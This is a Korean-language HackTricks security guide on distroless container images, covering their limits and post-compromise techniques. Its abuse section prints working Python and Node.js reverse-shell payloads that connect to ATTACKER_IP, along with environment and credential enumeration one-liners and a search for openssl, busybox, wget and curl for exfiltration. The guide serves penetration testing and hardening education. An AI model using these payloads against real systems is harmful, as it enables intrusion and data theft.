# <span class="translation-source-anchor" id="distroless-containers"></span>Distroless 컨테이너

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

**distroless** 컨테이너 이미지는 **특정 애플리케이션 하나를 실행하는 데 필요한 최소한의 런타임 구성 요소**를 제공하면서, 패키지 관리자, 셸, 방대한 범용 사용자 공간 유틸리티 등 일반적인 배포판 도구는 의도적으로 제거합니다. 실제로 distroless 이미지에는 애플리케이션 바이너리나 런타임, 공유 라이브러리, 인증서 번들, 그리고 매우 단순한 파일 시스템 구성만 포함되는 경우가 많습니다. <sup>[[1]](#references)</sup>

distroless가 새로운 커널 격리 기본 요소라는 뜻은 아닙니다. Distroless는 **이미지 설계 전략**입니다. 컨테이너를 커널이 격리하는 방식을 바꾸는 것이 아니라, 컨테이너 파일 시스템 **내부에서** 사용할 수 있는 항목을 바꿉니다. 이 구분은 중요합니다. distroless는 공격자가 코드 실행 권한을 얻은 뒤 사용할 수 있는 도구를 줄여 주로 환경을 강화하기 때문입니다. 네임스페이스, seccomp, capabilities, AppArmor, SELinux 또는 다른 런타임 격리 메커니즘을 대체하지는 않습니다.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Distroless가 필요한 이유

Distroless 이미지는 주로 다음 항목을 줄이는 데 사용됩니다.

- 이미지 크기
- 이미지 운영의 복잡성
- 취약점이 포함될 수 있는 패키지와 바이너리의 수
- 기본적으로 공격자가 사용할 수 있는 침해 후 도구의 수

이 때문에 distroless 이미지는 프로덕션 애플리케이션 배포에서 인기가 높습니다. 셸이나 패키지 관리자, 범용 도구가 거의 없는 컨테이너는 일반적으로 운영 측면에서 파악하기 쉽고, 침해된 후 대화형으로 악용하기도 더 어렵습니다.

잘 알려진 distroless 스타일 이미지 제품군의 예는 다음과 같습니다.

- Google의 distroless 이미지 <sup>[[1]](#references)</sup>
- Chainguard의 강화된/최소 이미지 <sup>[[2]](#references)</sup>

워크로드에 셸이 있는지 검토할 때는 정확한 이미지 태그를 확인하세요. [Google Distroless 디버그 이미지](https://github.com/GoogleContainerTools/distroless#debug-images)에는 `:debug` 및 `:debug-nonroot` 변형을 포함해 BusyBox 셸이 들어 있습니다. 문제 해결에는 해당 변형을 사용하고, 셸 없이 실행하도록 설계된 프로덕션 워크로드에는 이에 해당하는 비디버그 이미지를 선택하세요.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Distroless가 의미하지 않는 것

distroless 컨테이너는 다음과 같은 특성이 **자동으로** 적용되는 것은 아닙니다.

- 루트 권한 없이 실행됨
- 권한이 제한됨
- 자동으로 읽기 전용이 되는 것
- seccomp, AppArmor 또는 SELinux로 자동 보호되는 것
- 컨테이너 탈출로부터 자동으로 안전한 것

`--privileged`, 호스트 네임스페이스 공유, 위험한 바인드 마운트 또는 마운트된 런타임 소켓을 사용해 distroless 이미지를 실행하는 것도 가능합니다. 이 경우 이미지는 최소 구성일 수 있지만, 컨테이너는 여전히 치명적으로 안전하지 않을 수 있습니다. Distroless는 **사용자 공간 공격 표면**을 바꿀 뿐, **커널 신뢰 경계**를 바꾸지는 않습니다.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>일반적인 운영 특성

distroless 컨테이너를 침해했을 때 가장 먼저 알아차리는 점은 흔히 당연하게 여겼던 것들이 더 이상 성립하지 않는다는 것입니다. `sh`도, `bash`도, `ls`도, `id`도, `cat`도 없을 수 있으며, 때로는 일반적인 공격 기법이 예상하는 방식으로 작동하는 libc 기반 환경조차 없을 수 있습니다. 도구가 부족하면 디버깅, 사고 대응, 침해 후 활동이 달라지므로 이는 공격과 방어 모두에 영향을 미칩니다.

가장 흔한 양상은 다음과 같습니다.

- 애플리케이션 런타임은 있지만 그 밖의 것은 거의 없음
- 셸이 없으므로 셸 기반 페이로드가 실패함
- 도우미 바이너리가 없어 일반적인 열거용 한 줄 명령이 실패함
- 읽기 전용 rootfs나 쓰기 가능한 tmpfs 위치의 `noexec` 같은 파일 시스템 보호 기능도 흔히 적용되어 있음

이런 조합 때문에 보통 사람들이 “distroless의 무기화”를 이야기하게 됩니다.

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless와 침해 후 활동

distroless 환경에서 가장 큰 공격상의 어려움은 항상 최초의 RCE인 것은 아닙니다. 대개 그다음 단계가 더 큰 문제입니다. 침해된 워크로드에서 Python, Node.js, Java 또는 Go 같은 언어 런타임으로 코드 실행이 가능하다면 임의의 로직을 실행할 수는 있지만, 다른 Linux 대상에서 흔히 쓰이는 일반적인 셸 중심 워크플로를 통해 실행할 수는 없을 수도 있습니다.

따라서 침해 후 활동은 흔히 다음 세 가지 방향 중 하나로 바뀝니다.

1. 환경을 열거하고, 소켓을 열고, 파일을 읽거나 추가 페이로드를 준비하기 위해 **기존 언어 런타임을 직접 사용합니다** .
2. 파일 시스템이 읽기 전용이거나 쓰기 가능한 위치가 `noexec`로 마운트된 경우 **도구를 메모리에 직접 가져옵니다** .
3. 애플리케이션이나 종속 항목에 예상 밖으로 유용한 것이 포함되어 있다면 **이미지에 있는 기존 바이너리를 악용합니다** .

## <span class="translation-source-anchor" id="abuse"></span>악용

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>이미 갖춰진 런타임 열거하기

많은 distroless 컨테이너에는 셸이 없지만 애플리케이션 런타임은 여전히 있습니다. 대상이 Python 서비스라면 Python이 있습니다. 대상이 Node.js라면 Node가 있습니다. 이런 런타임만으로도 파일 열거, 환경 변수 읽기, 리버스 셸 열기, 메모리 내 실행 준비를 수행하기에 충분한 기능을 얻는 경우가 많으며, `/bin/sh`를 전혀 호출할 필요가 없습니다.

Python을 사용한 간단한 예:

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Node.js를 사용한 간단한 예:

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- 환경 변수 복구(여기에는 자격 증명이나 서비스 엔드포인트가 포함되는 경우가 많음)
- `/bin/ls` 없이 파일 시스템 열거
- 쓰기 가능한 경로와 마운트된 시크릿 식별

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>`/bin/sh` 없이 대화형 런타임 사용하기

이미지에 `sh`나 `bash`가 없으면 기존 셸 기반 리버스 셸은 실패합니다. 이 경우 존재하지 않는 셸을 실행하는 대신 설치된 언어 런타임에서 대화형 세션을 노출하세요.

예를 들어, 다음 Python 페이로드는 소켓을 통해 대화형 Python 콘솔을 리디렉션합니다:

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

이에 대응하는 Node.js 방식은 소켓으로 받은 JavaScript를 평가할 수 있습니다. 이는 JavaScript REPL이지 운영 체제 셸이 아닙니다. 파일 시스템, 프로세스, 네트워크 작업은 Node의 API를 통해 수행해야 합니다:

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

두 예제 모두 아웃바운드 연결과 사용 가능한 인터프리터가 필요하며, 인터프리터가 노출하는 기능만 제공합니다.

이미지에 예상과 달리 `/bin/sh`가 포함되어 있다면 기존 인터프리터 보조 셸 페이로드도 여전히 유용합니다. 진정한 셸리스 방식은 아니므로 별도로 소개합니다:

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

기존 Python 명령 루프 패턴은 `/bin/sh`가 있지만 대화형 PTY를 사용하기 불편할 때도 유용합니다. 실제 의존성을 명시해 여기에 수록했습니다. `subprocess.run(..., shell=True)`은 시스템 셸을 호출하므로 셸을 사용하지 않는 기법이 **아닙니다** .

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>전체 예제: 셸리스 Python 명령 루프

이미지에 Python은 있지만 셸이 전혀 없어도 로컬 Python REPL을 사용해 파일 시스템, 환경, 네트워크를 살펴볼 수 있습니다:

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

이 루프는 `/bin/sh`를 호출하지 않습니다. Python 표현식과 문을 직접 평가하므로, 작업에는 셸 명령이 아닌 Python API를 사용해야 합니다. 이러한 한계가 있더라도 기본 셸이 제공하는 기능 대부분을 여전히 수행할 수 있습니다. 파일 시스템 및 환경 열거, 데이터 접근, 네트워크 활동, 설치된 런타임을 통한 추가 페이로드 준비 등이 가능합니다.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>메모리 내 도구 실행

Distroless 이미지는 다음과 함께 사용되는 경우가 많습니다:

- `readOnlyRootFilesystem: true`
- 쓰기 가능하지만 `noexec`인 tmpfs(예: `/dev/shm`)
- 패키지 관리 도구의 부재

이러한 조합에서는 ‘바이너리를 디스크에 다운로드한 뒤 실행’하는 전형적인 워크플로가 안정적으로 작동하지 않습니다. 이런 경우에는 메모리 실행 기법이 주된 해법이 됩니다.

이에 관한 전용 페이지는 다음과 같습니다:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

여기서 가장 관련성이 높은 기법은 다음과 같습니다:

- `memfd_create` + 스크립팅 런타임을 통한 `execve` <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Python, Node.js 또는 PHP 서비스의 진입점은 템플릿 인젝션, 프로토타입 오염 또는 안전하지 않은 평가 같은 애플리케이션 버그일 수 있습니다. 프로세스 내부에서 코드 실행이 가능하다면 `/proc/self/mem` 기법으로 셸이나 디스크상의 실행 파일 없이 로더를 실행할 수 있습니다. 이 경우에도 실행 권한은 컨테이너 프로세스의 사용자 ID로 제한됩니다. 컨테이너 탈출에는 별도의 런타임 취약점이나 호스트 경계 취약점이 필요합니다. 필요한 전제 조건은 [읽기 전용/noexec/distroless 기법](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md)을 참조하세요.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>이미지에 포함된 기존 바이너리

일부 distroless 이미지에는 손상 후 유용하게 활용할 수 있는, 운영상 필요한 바이너리가 여전히 포함되어 있습니다. 자주 관찰되는 예로 `openssl`이 있는데, 애플리케이션에서 암호화 또는 TLS 관련 작업에 필요한 경우가 있기 때문입니다.

빠르게 검색할 때 사용할 패턴은 다음과 같습니다:

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

`openssl`이 있다면 다음 용도로 사용할 수 있습니다:

- 아웃바운드 TLS 연결
- 허용된 이그레스 채널을 통한 데이터 유출
- 인코딩되거나 암호화된 블롭을 통한 페이로드 데이터 준비

구체적인 악용 방법은 실제로 설치된 항목에 따라 다르지만, 핵심은 distroless가 ‘도구가 전혀 없음’을 뜻하는 게 아니라 ‘일반적인 배포판 이미지보다 도구가 훨씬 적음’을 뜻한다는 것입니다.

## <span class="translation-source-anchor" id="checks"></span>점검

이러한 점검의 목적은 해당 이미지가 실제로 distroless인지, 그리고 침해 후에도 어떤 런타임이나 보조 바이너리를 사용할 수 있는지 확인하는 것입니다.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

여기서 주목할 점:

- 셸은 없지만 Python이나 Node 같은 런타임이 있다면, 침해 후에는 런타임을 이용한 실행 방식으로 전환해야 합니다.
- 루트 파일 시스템이 읽기 전용이고 `/dev/shm`은 쓰기 가능하지만 `noexec`인 경우, 메모리 실행 기법이 훨씬 더 중요해집니다.
- `openssl`, `busybox` 또는 `java`와 같은 보조 바이너리가 있으면 추가 접근을 위한 기반을 마련하기에 충분한 기능을 제공할 수 있습니다.

## <span class="translation-source-anchor" id="runtime-defaults"></span>런타임 기본값

| 이미지 / 플랫폼 유형 | 기본 상태 | 일반적인 동작 | 흔히 수동으로 약화하는 방법 |
| --- | --- | --- | --- |
| Google Distroless 유형 이미지 | 설계상 최소한의 사용자 공간 | 셸과 패키지 관리자는 없고 애플리케이션/런타임 종속성만 포함 | 디버깅 계층이나 사이드카 셸을 추가하거나 busybox 또는 도구를 복사해 넣기 |
| Chainguard 최소 이미지 | 설계상 최소한의 사용자 공간 | 패키지 구성을 줄이고, 대개 하나의 런타임이나 서비스에 집중 | `:latest-dev` 또는 디버그 변형을 사용하거나 빌드 중 도구 복사하기 |
| Distroless 이미지를 사용하는 Kubernetes 워크로드 | Pod 구성에 따라 다름 | Distroless는 사용자 공간에만 영향을 줍니다. Pod의 보안 상태는 여전히 Pod 사양과 런타임 기본 설정에 따라 달라집니다. | 임시 디버그 컨테이너, 호스트 마운트, 권한 있는 Pod 설정 추가하기 |
| Distroless 이미지를 실행하는 Docker / Podman | 실행 플래그에 따라 다름 | 파일 시스템은 최소화되어 있지만, 런타임 보안은 여전히 플래그와 데몬 구성에 따라 달라집니다. | `--privileged`, 호스트 네임스페이스 공유, 런타임 소켓 마운트, 쓰기 가능한 호스트 바인드 |

핵심은 Distroless가 **이미지 속성**이지 런타임 보호 기능이 아니라는 점입니다. 그 가치는 침해 후 파일 시스템 내에서 사용할 수 있는 항목을 줄이는 데 있습니다. 빌드 도구가 최종 이미지에 포함되지 않도록 하는 일반적인 방법은 멀티 스테이지 빌드를 사용하는 것입니다. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>관련 페이지

distroless 환경에서 흔히 필요한 파일 시스템 및 메모리 실행 우회 기법:

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

distroless 워크로드에도 여전히 적용되는 컨테이너 런타임, 소켓 및 마운트 악용 기법:

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [GoogleContainerTools - Distroless 컨테이너 이미지](https://github.com/GoogleContainerTools/distroless)
- [2] [Chainguard Images 문서](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
